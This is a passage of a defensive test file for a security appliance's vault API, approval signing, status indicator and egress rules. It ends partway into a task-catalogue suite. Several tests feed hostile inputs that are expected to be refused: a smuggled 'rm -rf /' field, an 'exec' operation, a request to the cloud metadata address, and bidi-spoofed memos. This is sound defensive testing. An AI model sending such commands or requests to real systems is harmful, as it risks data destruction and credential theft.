// Purser OS Workstation (appliance/workstation/), checked without root, a TPM, KVM, GNOME or the network. The owner's
// list, one describe each: the vault's vsock API typed with zod on both sides; the vault refusing anything outside the
// API; the indicator's and the companion's state mapping; the egress rules; tasks only from the catalogue; outward
// actions only after the PIN and the key; no token or key in a file or a log; the knowledge base's graph and links;
// social posts never sent without confirmation; and no dead zones: every button and palette entry is an action with a
// working handler.
import { spawnSync } from "node:child_process";
import { createHash, generateKeyPairSync, sign as cryptoSign, type KeyObject } from "node:crypto";
import { mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { createServer, request } from "node:http";
import { connect as netConnect, createServer as createUnix, Socket, type AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { runInNewContext } from "node:vm";
import { ml_dsa65 } from "@noble/post-quantum/ml-dsa.js";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { approvalChallengeOf } from "../src/lib/challengeDomain.js";
import { termsHash, type Terms } from "../src/lib/terms.js";
import { hashPin, type OperatorKey, SETTINGS_RP, type Touch } from "../appliance/shell/src/auth.js";
import { CSP as SHELL_CSP } from "../appliance/shell/src/server.js";
import { newHybridKeys, publicOf } from "../appliance/shell/src/admin.js";
import { ACTIONS, CALL_IDS, APPS } from "../appliance/workstation/src/actions.js";
import { createAudit, verifyAudit } from "../appliance/workstation/src/audit.js";
import { createBroker, createLinkRelay, readLinkTarget, vsockRequest } from "../appliance/workstation/src/broker.js";
import { acceptModel, buildAsk, listModels, parseAnswer, sealSecret, type Http } from "../appliance/workstation/src/claude.js";
import { formatStatus, promptSegment } from "../appliance/workstation/src/cli.js";
import { defaults, egressDecision, egressRules, fetchAllow, renderNft, type Settings } from "../appliance/workstation/src/config.js";
import { createDesk, CSP, READS } from "../appliance/workstation/src/desk.js";
import { gate, outwardChallenge, createGrants, GRANT_MS } from "../appliance/workstation/src/gate.js";
import { createGated } from "../appliance/workstation/src/gated.js";
import { TIGHTEN } from "../appliance/workstation/src/guardMap.js";
import { CATALOGUE, runTask, Task, type Executors } from "../appliance/workstation/src/hub.js";
import { buildIndex, loadVault, parseNote, search, wikilinks, writeNote } from "../appliance/workstation/src/kb.js";
import { liveBackend } from "../appliance/workstation/src/live.js";
import { bookmarksToHtml, copyPlan, findWindows, mountPlan, wifiToKeyfile } from "../appliance/workstation/src/migrate.js";
import { confirmChallenge, VAULT_RP, verifyTouch, type PromptRequest } from "../appliance/workstation/src/prompt.js";
import { dispatch, draftNotes, dryRun, DISPATCHES } from "../appliance/workstation/src/releases.js";
import { confirm, draftHash, edit, LINKEDIN_SCOPE, newDraft, publish } from "../appliance/workstation/src/socials.js";
import { authenticatorData, createVault } from "../appliance/workstation/src/vault.js";
import { API_OPS, MAX_PENDING, parseRequest, SEED_PORT, VAULT_CID } from "../appliance/workstation/src/vaultApi.js";
import { frame, handleMessage } from "../appliance/workstation/src/vaultNm.js";
import { indicatorView, notifications, petView } from "../appliance/workstation/rootfs/usr/share/gnome-shell/extensions/purser@purser.os/state.js";
import { sampleBackend, SAMPLE_KB } from "../appliance/workstation/branding/sample.js";
import { FakeDocument, textOf } from "./support/fakeDom.js";

const ROOT = process.cwd();
const WS = join(ROOT, "appliance/workstation");
const NOW = Date.parse("2026-12-04T14:08:00Z");

// ---------------------------------------------------------------------------------------------------------------
// Fixtures: terms, a FIDO2 authenticator (P-256), the vault's ML-DSA-65 key
const terms = (over: Record<string, unknown> = {}): Terms => ({ schema: "kit11.approval-terms/v1", kind: "supplier_payment", proposal_id: "P-0042", expires_at: "2026-12-04T15:00:00Z", payee: "Demo Supplier GmbH", amount: "1850.00", currency: "EUR", ...over } as Terms);
interface Fido { pem: string; priv: KeyObject; credential_id: string }
function fidoKey(): Fido {
  const k = generateKeyPairSync("ec", { namedCurve: "P-256" });
  return { pem: k.publicKey.export({ type: "spki", format: "pem" }).toString(), priv: k.privateKey, credential_id: Buffer.from("test-credential-0001").toString("base64url") };
}
/** What fido2-assert -G returns for a touch: authData (rpIdHash, flags, counter) and an ES256 signature over authData || cdh. */
function touchOf(f: Fido, cdhB64: string, o: { rp?: string; up?: boolean } = {}) {
  const auth = Buffer.concat([createHash("sha256").update(o.rp ?? VAULT_RP).digest(), Buffer.from([o.up === false ? 0x00 : 0x01]), Buffer.from([0, 0, 0, 7])]);
  const sig = cryptoSign("sha256", Buffer.concat([auth, Buffer.from(cdhB64, "base64")]), { key: f.priv, dsaEncoding: "der" });
  return { client_data_hash: cdhB64, authenticator_data: auth.toString("base64"), signature: sig.toString("base64") };
}
const seed = new Uint8Array(32).fill(9);
const pq = ml_dsa65.keygen(seed);
const flush = () => new Promise((r) => setTimeout(r, 20));

function vaultWith(answer: (r: PromptRequest) => unknown, o: { touchKey?: Fido | null; now?: () => number; sealed?: boolean } = {}) {
  const fido = o.touchKey === undefined ? fidoKey() : o.touchKey;
  const prompts: PromptRequest[] = [];
  const vault = createVault({
    config: { rp_id: "cloud.purser.test", origin: "https://cloud.purser.test", credential_id: "dmF1bHQtY3JlZGVudGlhbC0wMDE", phrase: ["harbour", "lantern", "cedar"] },
    secretKey: o.sealed ? null : pq.secretKey,
    touchKey: fido ? { rp_id: VAULT_RP, credential_id: fido.credential_id, public_key_pem: fido.pem } : null,
    prompt: async (r) => { prompts.push(r); return answer(r); },
    base: () => ({ measured: true, image: "0123456789abcdef", n2: "authenticated" }),
    now: o.now ?? (() => NOW),
  });
  return { vault, fido, prompts };
}
const ask = async (v: { handle: (l: string) => Promise<string> }, msg: unknown) => JSON.parse(await v.handle(typeof msg === "string" ? msg : JSON.stringify(msg))) as Record<string, unknown> & { ok: boolean; code?: string; approval?: { state: string; assertion?: Record<string, string>; reason?: string } };

// ---------------------------------------------------------------------------------------------------------------
describe("the vault's vsock API: typed with zod on both sides", () => {
  // The TypeScript constants and the host's and guest's scripts agree: the seed's port and the vault's guest CID.
  it("hands the seed over on SEED_PORT to the guest at VAULT_CID, as the scripts do", () => {
    const rd = (p: string) => readFileSync(join(WS, p), "utf8");
    expect(rd("rootfs/usr/libexec/purser/purser-vault-serve-seed")).toContain(`sock=/run/purser-vault/vsock.sock_${SEED_PORT}\n`);
    expect(rd("vault/vault-init")).toContain(`VSOCK-CONNECT:2:${SEED_PORT} `);
    expect(rd("rootfs/usr/libexec/purser/purser-vault-config")).toContain(`"vsock":{"guest_cid":${VAULT_CID},`);
  });

  it("accepts exactly its operations (approvals, and the enrolment of its passkey), with strict shapes", () => {
    expect([...API_OPS]).toEqual(["status", "approval.request", "approval.result", "approval.cancel", "enrol.request", "enrol.result"]);
    const t = terms();
    expect(parseRequest(JSON.stringify({ op: "status", id: "s-00000001" })).ok).toBe(true);
    expect(parseRequest(JSON.stringify({ op: "approval.request", id: "a-00000001", terms: t, expect_terms_sha256: termsHash(t) })).ok).toBe(true);
    expect(parseRequest(JSON.stringify({ op: "approval.result", id: "r-00000001", request: "a-00000001" })).ok).toBe(true);
  });
  it("refuses anything else: other operations, extra members, a challenge, numbers in the terms, size, not JSON", () => {
    const t = terms();
    const refused = (m: unknown) => { const r = parseRequest(typeof m === "string" ? m : JSON.stringify(m)); expect(r.ok).toBe(false); return r.ok ? "" : r.code; };
    expect(refused({ op: "sign", id: "x-00000001", hash: "a".repeat(64) })).toBe("not_in_api");
    expect(refused({ op: "prompt.answer", id: "x-00000001", decision: "confirm" })).toBe("not_in_api");
    expect(refused({ op: "approval.confirm", id: "x-00000001" })).toBe("not_in_api");
    expect(refused({ op: "status", id: "s-00000001", shell: "rm -rf /" })).toBe("not_in_api");
    expect(refused({ op: "approval.request", id: "a-00000001", terms: t, expect_terms_sha256: termsHash(t), challenge: "AAAA" })).toBe("bad_terms");
    expect(refused({ op: "approval.request", id: "a-00000001", terms: { ...t, amount: 1850 }, expect_terms_sha256: termsHash(t) })).toBe("bad_terms");
    expect(refused({ op: "approval.request", id: "a-00000001", terms: { ...t, origin: "https://evil.test\u0007" }, expect_terms_sha256: termsHash(t) })).toBe("bad_terms");
    expect(refused("not json")).toBe("not_json");
    expect(refused(JSON.stringify({ op: "status", id: "s-00000001", pad: "x".repeat(20_000) }))).toBe("too_large");
  });
  it("the broker parses before it forwards, and parses the vault's reply before it passes it on", async () => {
    const seen: string[] = [];
    let reply = (line: string) => JSON.stringify({ ok: true, id: (JSON.parse(line) as { id: string }).id, status: { vault: "ready", measured: true, image: "0123456789abcdef", key_host: "ready", n2: "authenticated", pending: 0, fido2: "enrolled" } });
    const dir = mkdtempSync(join(tmpdir(), "purser-broker-"));
    const sock = join(dir, "api.sock");
    const broker = createBroker({ forward: async (l) => { seen.push(l); return reply(l); } });
    await new Promise<void>((r) => broker.listen(sock, r));
    const call = (m: string) => new Promise<Record<string, unknown>>((resolve) => { const s = netConnect(sock); let b = ""; s.on("connect", () => s.write(`${m}\n`)); s.on("data", (c: Buffer) => (b += c)); s.on("end", () => resolve(JSON.parse(b) as Record<string, unknown>)); });
    expect((await call(JSON.stringify({ op: "status", id: "s-00000001" }))).ok).toBe(true);
    expect((await call(JSON.stringify({ op: "exec", id: "e-00000001", cmd: "id" }))).code).toBe("not_in_api");
    expect(seen).toHaveLength(1); // the refused request never reached the vault
    reply = () => JSON.stringify({ ok: true, id: "s-00000001", status: { vault: "pwned" } });
    expect((await call(JSON.stringify({ op: "status", id: "s-00000001" }))).code).toBe("internal");
    reply = () => JSON.stringify({ ok: true, id: "s-99999999", status: { vault: "ready", measured: true, image: "0123456789abcdef", key_host: "ready", n2: "authenticated", pending: 0, fido2: "enrolled" } });
    expect((await call(JSON.stringify({ op: "status", id: "s-00000001" }))).message).toMatch(/another request/);
    broker.close(); rmSync(dir, { recursive: true, force: true });
  });
  it("speaks Firecracker's hybrid vsock handshake (CONNECT <port>, OK <port>) and refuses without it", async () => {
    const dir = mkdtempSync(join(tmpdir(), "purser-vsock-"));
    const uds = join(dir, "vsock.sock");
    let ack = true;
    const fc = createUnix((s) => { let b = ""; s.on("data", (c) => { b += c.toString(); const lines = b.split("\n"); if (lines.length > 1 && lines[0] === "CONNECT 5100") { if (!ack) { s.end("NO\n"); return; } if (lines.length === 2 && !lines[1]) s.write("OK 1073741824\n"); if (lines.length >= 3) s.end(`echo:${lines[1]}\n`); } }); });
    await new Promise<void>((r) => fc.listen(uds, r));
    expect(await vsockRequest(uds, 5100, "hello")).toBe("echo:hello");
    ack = false;
    expect(await vsockRequest(uds, 5100, "hello")).toBeNull();
    fc.close(); rmSync(dir, { recursive: true, force: true });
  });
  it("N2's relay dials only N1's one configured address, never a name", async () => {
    expect(readLinkTarget("HUB=203.0.113.10:7443\n")).toEqual({ host: "203.0.113.10", port: 7443 });
    expect(readLinkTarget("HUB=n1.example.com:7443")).toBeNull();
    expect(readLinkTarget("HUB=999.1.1.1:7443")).toBeNull();
    const dialled: string[] = [];
    const dir = mkdtempSync(join(tmpdir(), "purser-relay-"));
    const relay = createLinkRelay({ target: { host: "203.0.113.10", port: 7443 }, dial: (h, p) => { dialled.push(`${h}:${p}`); const s = new Socket(); setImmediate(() => s.destroy()); return s; } });
    await new Promise<void>((r) => relay.listen(join(dir, "l.sock"), r));
    await new Promise<void>((r) => { const c = netConnect(join(dir, "l.sock")); c.on("connect", () => { c.write("GET http://169.254.169.254/ HTTP/1.1\r\n\r\n"); setTimeout(() => { c.destroy(); r(); }, 50); }); c.on("error", () => r()); });
    expect(dialled).toEqual(["203.0.113.10:7443"]);
    relay.close(); rmSync(dir, { recursive: true, force: true });
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the vault: approves only what the person confirmed on its own screen, refuses everything else", () => {
  it("end to end: its own hash, the trusted prompt, a verified touch, then an ML-DSA-65 signature over the approval challenge", async () => {
    const t = terms();
    const { vault, fido, prompts } = vaultWith((r) => ({ request: r.request, decision: "confirm", fido2: touchOf(fido!, r.confirm_challenge) }));
    const first = await ask(vault, { op: "approval.request", id: "a-00000001", terms: t, expect_terms_sha256: termsHash(t) });
    expect(first.approval!.state).toBe("waiting");
    await flush();
    expect(prompts[0]!.terms_sha256).toBe(termsHash(t));
    expect(prompts[0]!.phrase).toEqual(["harbour", "lantern", "cedar"]);
    expect(prompts[0]!.fields).toContainEqual(["payee", "Demo Supplier GmbH"]);
    const done = await ask(vault, { op: "approval.result", id: "r-00000001", request: "a-00000001" });
    expect(done.approval!.state).toBe("approved");
    const a = done.approval!.assertion!;
    const cd = JSON.parse(Buffer.from(a.client_data_json!, "base64url").toString()) as { challenge: string; origin: string; type: string };
    expect(cd).toMatchObject({ type: "webauthn.get", origin: "https://cloud.purser.test", challenge: await approvalChallengeOf(termsHash(t)) });
    const msg = Buffer.concat([Buffer.from(a.authenticator_data!, "base64url"), createHash("sha256").update(Buffer.from(a.client_data_json!, "base64url")).digest()]);
    expect(ml_dsa65.verify(Buffer.from(a.signature!, "base64url"), msg, pq.publicKey)).toBe(true);
    expect(Buffer.from(a.authenticator_data!, "base64url").equals(authenticatorData("cloud.purser.test", 1))).toBe(true);
  });
  it("one cent changed: the desktop's claimed hash no longer matches, nothing is shown or signed", async () => {
    const t = terms();
    const { vault, prompts } = vaultWith(() => { throw new Error("must not prompt"); });
    const r = await ask(vault, { op: "approval.request", id: "a-00000002", terms: { ...t, amount: "1850.01" }, expect_terms_sha256: termsHash(t) });
    expect(r.code).toBe("hash_mismatch");
    expect(prompts).toHaveLength(0);
  });
  // 24 Dec 2026: the screen showed the first 16 members by name and 120 characters of each, and the vault signed the rest.
  it("signs only what the screen can show whole: a 17th member, 121 characters, an odd name or a hidden character is refused", async () => {
    const many = (n: number) => Object.fromEntries(Array.from({ length: n }, (_, i) => [`m${String(i).padStart(2, "0")}`, "x"]));
    const base = Object.keys(terms()).filter((k) => !["schema", "kind", "proposal_id", "expires_at"].includes(k)).length;
    let n = 0;
    const send = async (over: Record<string, unknown>) => {
      const t = terms(over), { vault, prompts } = vaultWith(() => new Promise(() => undefined));
      const r = await ask(vault, { op: "approval.request", id: `a-1000000${n++}`, terms: t, expect_terms_sha256: termsHash(t) });
      return { code: r.code ?? "asked", message: String(r.message ?? ""), fields: prompts[0]?.fields ?? null };
    };
    expect(await send(many(16 - base))).toMatchObject({ code: "asked", fields: { length: 16 } });
    expect(await send(many(17 - base))).toMatchObject({ code: "bad_terms", fields: null, message: expect.stringMatching(/17 rows/) });
    expect((await send({ memo: "y".repeat(120) })).code).toBe("asked");
    for (const over of [{ memo: "y".repeat(121) }, { "Payee ": "Thief Ltd" }, { memo: "to \u202eretsevnI" }, { memo: "Fjord\u200b Textiles" }, { memo: "two\nlines" }, { refund: { to: { deep: "x" } } }, { memo: "" }]) {
      const r = await send(over);
      if ("memo" in over && over.memo === "") expect(r.fields).toContainEqual(["memo", "(empty)"]);
      else expect(r, JSON.stringify(over)).toMatchObject({ code: "bad_terms", fields: null });
    }
  });

  it("a batch shows each payment on its own row, a policy change each rule, both with their number", async () => {
    const line = (id: string, amount: string, over: Record<string, unknown> = {}) => { const t = { ...terms({ proposal_id: id, amount, vendor: "Bergtex Textil GmbH", iban_last4: "3000", ...over }), payee: undefined }; const clean = JSON.parse(JSON.stringify(t)) as Terms; return { proposal_id: id, kind: "supplier_payment", terms_sha256: termsHash(clean), terms: clean }; };
    const batch = (lines: unknown[], over: Record<string, unknown> = {}) => ({ schema: "kit11.approval-terms/v1", kind: "payment_batch", proposal_id: "P-0050", expires_at: "2026-12-04T15:00:00Z", count: String(lines.length), totals: { EUR: "30.00", USD: "5.00" }, test_money: true, lines, ...over }) as unknown as Terms;
    let n = 0;
    const send = async (t: Terms) => {
      const { vault, prompts } = vaultWith(() => new Promise(() => undefined));
      const r = await ask(vault, { op: "approval.request", id: `a-2000000${n++}`, terms: t, expect_terms_sha256: termsHash(t) });
      return { code: r.code ?? "asked", fields: prompts[0]?.fields ?? null };
    };
    const two = await send(batch([line("P-0001", "10.00"), line("P-0002", "20.00", { platform_fee: { amount: "0.10", currency: "EUR" } })]));
    expect(two.fields).toEqual([
      ["count", "2"], ["lines", "2 in all"],
      ["lines.1", "P-0001: EUR 10.00 to Bergtex Textil GmbH, account ending 3000"],
      ["lines.2", "P-0002: EUR 20.00 plus EUR 0.10 fee to Bergtex Textil GmbH, account ending 3000"],
      ["test_money", "true"], ["totals", "EUR 30.00, USD 5.00"],
    ]);
    // A line that names no payee, or whose own hash is not that of its terms, is not one a person can check.
    expect((await send(batch([line("P-0001", "10.00", { vendor: null })]))).code).toBe("bad_terms");
    expect((await send(batch([{ ...line("P-0001", "10.00"), terms_sha256: "0".repeat(64) }]))).code).toBe("bad_terms");
    expect((await send(batch(Array.from({ length: 13 }, (_, i) => line(`P-01${i + 10}`, "1.00"))))).code).toBe("bad_terms");

    const change = { schema: "kit11.approval-terms/v1", kind: "policy_change", proposal_id: "P-0051", expires_at: "2026-12-04T15:00:00Z", reason: "two rules", changes: [{ key: "ap.auto_max", label: "Limit", from: "500", to: "900" }, { key: "payee.vop", label: "Name check", from: "on", to: "off" }] } as unknown as Terms;
    expect((await send(change)).fields).toEqual([
      ["changes", "2 in all"], ["changes.1", "key ap.auto_max, label Limit, from 500, to 900"], ["changes.2", "key payee.vop, label Name check, from on, to off"], ["reason", "two rules"],
    ]);
  });

  it("refuses a touch over another challenge, for another relying party, without user presence, and a refusal on the screen", async () => {
    for (const [name, make] of [
      ["another challenge", (f: Fido) => touchOf(f, confirmChallenge(Buffer.alloc(32, 1).toString("base64url")).toString("base64"))],
      ["another relying party", (f: Fido, r: PromptRequest) => touchOf(f, r.confirm_challenge, { rp: SETTINGS_RP })],
      ["no user presence", (f: Fido, r: PromptRequest) => touchOf(f, r.confirm_challenge, { up: false })],
      ["another key", (_f: Fido, r: PromptRequest) => touchOf(fidoKey(), r.confirm_challenge)],
    ] as const) {
      const t = terms({ proposal_id: `P-${name.length}` });
      const { vault, fido } = vaultWith((r) => ({ request: r.request, decision: "confirm", fido2: make(fido!, r) }));
      await ask(vault, { op: "approval.request", id: "a-00000003", terms: t, expect_terms_sha256: termsHash(t) });
      await flush();
      const r = await ask(vault, { op: "approval.result", id: "r-00000003", request: "a-00000003" });
      expect(r.approval!.state, name).toBe("refused");
    }
    const t = terms();
    const { vault } = vaultWith((r) => ({ request: r.request, decision: "refuse" }));
    await ask(vault, { op: "approval.request", id: "a-00000004", terms: t, expect_terms_sha256: termsHash(t) });
    await flush();
    expect((await ask(vault, { op: "approval.result", id: "r-00000004", request: "a-00000004" })).approval!.reason).toMatch(/refused on the trusted prompt/);
  });
  it("refuses expired terms, a reused id, a flood beyond MAX_PENDING, a sealed key, no enrolled key, unknown requests", async () => {
    const t = terms();
    const slow = vaultWith(() => new Promise(() => undefined));
    expect((await ask(slow.vault, { op: "approval.request", id: "a-00000005", terms: { ...t, expires_at: "2026-12-04T14:00:00Z" }, expect_terms_sha256: termsHash({ ...t, expires_at: "2026-12-04T14:00:00Z" } as Terms) })).code).toBe("expired");
    for (let i = 0; i < MAX_PENDING; i++) { const ti = terms({ proposal_id: `P-10${i}` }); expect((await ask(slow.vault, { op: "approval.request", id: `a-0000010${i}`, terms: ti, expect_terms_sha256: termsHash(ti) })).ok).toBe(true); }
    const extra = terms({ proposal_id: "P-199" });
    expect((await ask(slow.vault, { op: "approval.request", id: "a-00000199", terms: extra, expect_terms_sha256: termsHash(extra) })).code).toBe("busy");
    expect((await ask(slow.vault, { op: "approval.request", id: "a-00000100", terms: extra, expect_terms_sha256: termsHash(extra) })).code).toBe("duplicate");
    expect((await ask(vaultWith(() => null, { sealed: true }).vault, { op: "approval.request", id: "a-00000006", terms: t, expect_terms_sha256: termsHash(t) })).code).toBe("sealed");
    expect((await ask(vaultWith(() => null, { touchKey: null }).vault, { op: "approval.request", id: "a-00000007", terms: t, expect_terms_sha256: termsHash(t) })).code).toBe("sealed");
    expect((await ask(slow.vault, { op: "approval.result", id: "r-00000008", request: "a-77777777" })).code).toBe("unknown_request");
    expect((await ask(slow.vault, { op: "approval.cancel", id: "c-00000001", request: "a-00000100" })).approval!.state).toBe("cancelled");
  });
  it("a desktop request outside the API is refused by the vault itself, whatever the broker let through", async () => {
    const { vault } = vaultWith(() => null);
    for (const m of [{ op: "export_key", id: "x-00000001" }, { op: "sign", id: "x-00000002", challenge: "AA" }, { op: "status", id: "x-00000003", as: "root" }, "{", ""]) {
      const r = await ask(vault, m);
      expect(r.ok).toBe(false);
    }
  });
  it("the touch check is the vault's: verifyTouch needs the exact challenge, the vault's rp and the enrolled key", () => {
    const f = fidoKey();
    const ch = confirmChallenge(Buffer.alloc(32, 3).toString("base64url"));
    const key = { rp_id: VAULT_RP, public_key_pem: f.pem };
    expect(verifyTouch({ fido2: touchOf(f, ch.toString("base64")) }, ch, key).ok).toBe(true);
    expect(verifyTouch({ fido2: touchOf(f, ch.toString("base64")) }, confirmChallenge(Buffer.alloc(32, 4).toString("base64url")), key).ok).toBe(false);
  });
});

// ---------------------------------------------------------------------------------------------------------------
// eslint-disable-next-line no-control-regex -- terminal colours
const stripAnsi = (x: string) => x.replace(/\x1b\[[0-9;]*m/g, "");

describe("the top-bar indicator and the companion: their state mapping", () => {
  const live = (over: Record<string, unknown> = {}) => ({ at: new Date(NOW).toISOString(), guard: { state: "ok", incidents: 0, proposals: 0 }, vault: { state: "ready", pending: 0 }, n1: "authenticated", approvals: { waiting: 0 }, update: { state: "current", due: false }, keys: { rotation_due: false }, ...over });
  it("green only when the guard, the vault and the link all answer good, live", () => {
    expect(indicatorView(live(), NOW).level).toBe("ok");
    expect(indicatorView(live({ n1: "unknown" }), NOW).level).toBe("unknown");
    expect(indicatorView(live(), NOW + 121_000).level).toBe("unknown");
    expect(indicatorView(null, NOW).level).toBe("unknown");
    expect(indicatorView({ ...live(), at: "yesterday" }, NOW).rows.every((r) => r.level === "off")).toBe(true);
  });
  it("red for an incident, a vault down or degraded, a link down; amber for what waits on the person", () => {
    expect(indicatorView(live({ guard: { state: "incident", incidents: 2 } }), NOW).level).toBe("alert");
    expect(indicatorView(live({ vault: { state: "down" } }), NOW).level).toBe("alert");
    expect(indicatorView(live({ n1: "down" }), NOW).level).toBe("alert");
    const a = indicatorView(live({ approvals: { waiting: 3 } }), NOW);
    expect([a.level, a.badge]).toEqual(["attention", "3"]);
    expect(indicatorView(live({ approvals: { waiting: 250 } }), NOW).badge).toBe("99+");
    expect(indicatorView(live({ vault: { state: "sealed" } }), NOW).level).toBe("attention");
    expect(indicatorView(live({ update: { due: true, version: "45.1" } }), NOW).rows.some((r) => r.id === "update")).toBe(true);
    expect(indicatorView(live({ update: { state: "staged", due: true, version: "45.212" } }), NOW).rows.find((r) => r.id === "update")!.value).toBe("45.212: ready for the next restart");
    expect(petView(live({ update: { state: "staged", due: true } }), NOW).says).toBe("An update is ready for the next restart.");
    expect(indicatorView(live({ guard: { state: "made-up" } }), NOW).rows[0]!.value).toBe("Not checked");
  });
  it("notifies a new approval and a new incident, not on the first read and not twice", () => {
    expect(notifications(null, live({ approvals: { waiting: 1 } }), NOW)).toEqual([]);
    expect(notifications(live(), live({ approvals: { waiting: 1 } }), NOW).map((n) => n.id)).toEqual(["approvals"]);
    // X-591-047: the CFO's phone signs, as the Approvals page says; the notice sends no one to another screen.
    expect(notifications(live(), live({ approvals: { waiting: 1 } }), NOW)[0]!.body).toMatch(/1 waiting for the CFO's Face ID/);
    expect(notifications(live({ approvals: { waiting: 1 } }), live({ approvals: { waiting: 1 } }), NOW)).toEqual([]);
    const inc = notifications(live(), live({ guard: { state: "incident", incidents: 1 } }), NOW);
    expect(inc[0]).toMatchObject({ id: "guard", urgency: "critical", open: "security" });
    expect(notifications(live(), live({ vault: { state: "down" } }), NOW).map((n) => n.id)).toEqual(["vault"]);
  });
  it("the companion: alert > note > nudge > calm > sleep; still under reduced motion; gone when turned off; opens Ask", () => {
    expect(petView(live(), NOW).mood).toBe("calm");
    expect(petView(live({ guard: { state: "incident", incidents: 1 }, approvals: { waiting: 2 } }), NOW).mood).toBe("alert");
    expect(petView(live({ approvals: { waiting: 2 }, update: { due: true } }), NOW)).toMatchObject({ mood: "note", says: "2 approvals waiting." });
    expect(petView(live({ update: { due: true } }), NOW).mood).toBe("nudge");
    expect(petView(live({ keys: { rotation_due: true } }), NOW).says).toMatch(/rotation/);
    expect(petView(null, NOW)).toMatchObject({ mood: "sleep", animation: "none", periodMs: 0 });
    expect(petView(live(), NOW, { reducedMotion: true })).toMatchObject({ mood: "calm", animation: "none", periodMs: 0 });
    expect(petView(live(), NOW, { enabled: false }).visible).toBe(false);
    expect(petView(live(), NOW).open).toBe("ask");
    for (const m of ["calm", "alert", "note", "nudge", "sleep"]) for (const f of ["a", "b"]) expect(statSync(join(WS, `rootfs/usr/share/gnome-shell/extensions/purser@purser.os/icons/pet-${m}-${f}.svg`)).size).toBeGreaterThan(200);
  });
  it("the companion animates by swapping two frames at its period, never a busy loop", () => {
    const ext = readFileSync(join(WS, "rootfs/usr/share/gnome-shell/extensions/purser@purser.os/extension.js"), "utf8");
    expect(ext).toMatch(/Math\.max\(250, pet\.periodMs \/ 2\)/);
    expect(ext).not.toMatch(/requestAnimationFrame|setInterval\(|PRIORITY_HIGH/);
    expect(ext).toMatch(/enable_animations/);
  });
  // The prompt's function, run through test/support/source-call.sh with the script's path as an argument (no command string).
  const segment = (dir: string) => spawnSync(join(ROOT, "test/support/source-call.sh"), [join(WS, "rootfs/etc/profile.d/purser-prompt.sh"), "__purser_segment"], { env: { ...process.env, XDG_RUNTIME_DIR: dir }, encoding: "utf8" });
  it("the shell prompt's segment (bash, from the state file) and `purser status`", () => {
    const dir = mkdtempSync(join(tmpdir(), "purser-prompt-"));
    mkdirSync(join(dir, "purser"));
    writeFileSync(join(dir, "purser/state.json"), JSON.stringify(live({ at: new Date().toISOString(), approvals: { waiting: 2 } })));
    const r = segment(dir);
    expect(stripAnsi(r.stdout)).toBe("⛨ vault N1 ✎2");
    writeFileSync(join(dir, "purser/state.json"), JSON.stringify(live({ at: "2020-01-01T00:00:00Z" })));
    expect(stripAnsi(segment(dir).stdout)).toBe("⛨ ?");
    rmSync(dir, { recursive: true, force: true });
    expect(promptSegment(live({ approvals: { waiting: 2 } }), NOW, false)).toBe("⛨ vault N1 ✎2");
    expect(formatStatus(null, NOW, false)).toMatch(/no live answer/);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the egress rules", () => {
  const s: Settings = { ...defaults(), cloud_host: "cloud.purser.test", n1: { host: "203.0.113.10", port: 7443 } };
  it("off by default but Purser Cloud and the image updates; the fetch proxy allows exactly what is on", () => {
    expect(fetchAllow(defaults())).toEqual([]);
    expect(fetchAllow(s)).toEqual([{ host: "cloud.purser.test", port: 443 }]);
    const on = { ...s, claude: { enabled: true, model: "m-1-2-3" }, github: { ...s.github, enabled: true } };
    expect(fetchAllow(on).map((a) => a.host).sort()).toEqual(["api.anthropic.com", "api.github.com", "cloud.purser.test"]);
    expect(egressRules(defaults()).filter((r) => r.on).map((r) => r.host)).toEqual(["ghcr.io", "pkg-containers.githubusercontent.com"]);
  });
  it("the vault has no network; N2's relay reaches N1's one address; nothing else gets through", () => {
    expect(egressDecision(s, "purser-vault-vm", "203.0.113.10", 7443).allow).toBe(false);
    expect(egressDecision(s, "purser-vault", "203.0.113.10", 7443).allow).toBe(true);
    expect(egressDecision(s, "purser-vault", "203.0.113.10", 443).allow).toBe(false);
    expect(egressDecision(s, "purser-desk", "api.anthropic.com", 443).allow).toBe(false);
    expect(egressDecision(s, "purser-desk", "evil.example", 443).allow).toBe(false);
  });
  it("the nftables rules hold the vault's broker and the gate, and parse (nft -c where nft runs)", () => {
    const nft = renderNft(s);
    expect(nft).toMatch(/skuid "purser-vault" ip daddr 203\.0\.113\.10 tcp dport 7443 accept/);
    expect(nft).toMatch(/skuid "purser-vault" counter drop/);
    expect(nft).toMatch(/skuid "purser-gate" counter drop/);
    expect(renderNft(defaults())).not.toMatch(/daddr .* tcp dport 7443 accept/);
    const dir = mkdtempSync(join(tmpdir(), "purser-nft-"));
    writeFileSync(join(dir, "w.nft"), nft.replace(/"@DESKTOP_USER@"/g, '"root"').replace(/"purser-(vault|gate|uptime|uptime-egress)"/g, '"root"'));
    const r = spawnSync("nft", ["-c", "-f", join(dir, "w.nft")], { encoding: "utf8" });
    if (r.status !== null && !/Operation not permitted|cache initialization/.test(r.stderr)) expect(r.status, r.stderr).toBe(0);
    rmSync(dir, { recursive: true, force: true });
  });
  it("the guard on the workstation still only tightens", () => {
    expect(TIGHTEN(["loginctl", "terminate-user", "approver"])).toEqual(["loginctl", "lock-sessions"]);
    expect(TIGHTEN(["networkctl", "down", "wg0"])).toEqual(["systemctl", "stop", "purser-vault-broker.service"]);
    expect(TIGHTEN(["usbguard", "set-parameter", "InsertedDevicePolicy", "reject"])).toEqual(["usbguard", "set-parameter", "InsertedDevicePolicy", "reject"]);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the agents hub: tasks only from the catalogue; outward actions only after the PIN and the key", () => {
  const op = (() => { const f = fidoKey(); const key: OperatorKey = { rp_id: SETTINGS_RP, credential_id: f.credential_id, public_key_pem: f.pem, type: "es256" }; return { f, key }; })();
  const state = { pinRecord: hashPin("12345678", 1 << 10), key: op.key, lockout: { failures: 0, lockouts: 0, locked_until: 0 } };
  const goodTouch = (c: Buffer) => verifyTouch({ fido2: touchOf(op.f, c.toString("base64"), { rp: SETTINGS_RP }) }, c, op.key);
  const ran: string[] = [];
  const executors = Object.fromEntries((Object.keys(CATALOGUE) as (keyof typeof CATALOGUE)[]).map((k) => [k, async () => { ran.push(k); return { summary: `${k} done` }; }])) as unknown as Executors;
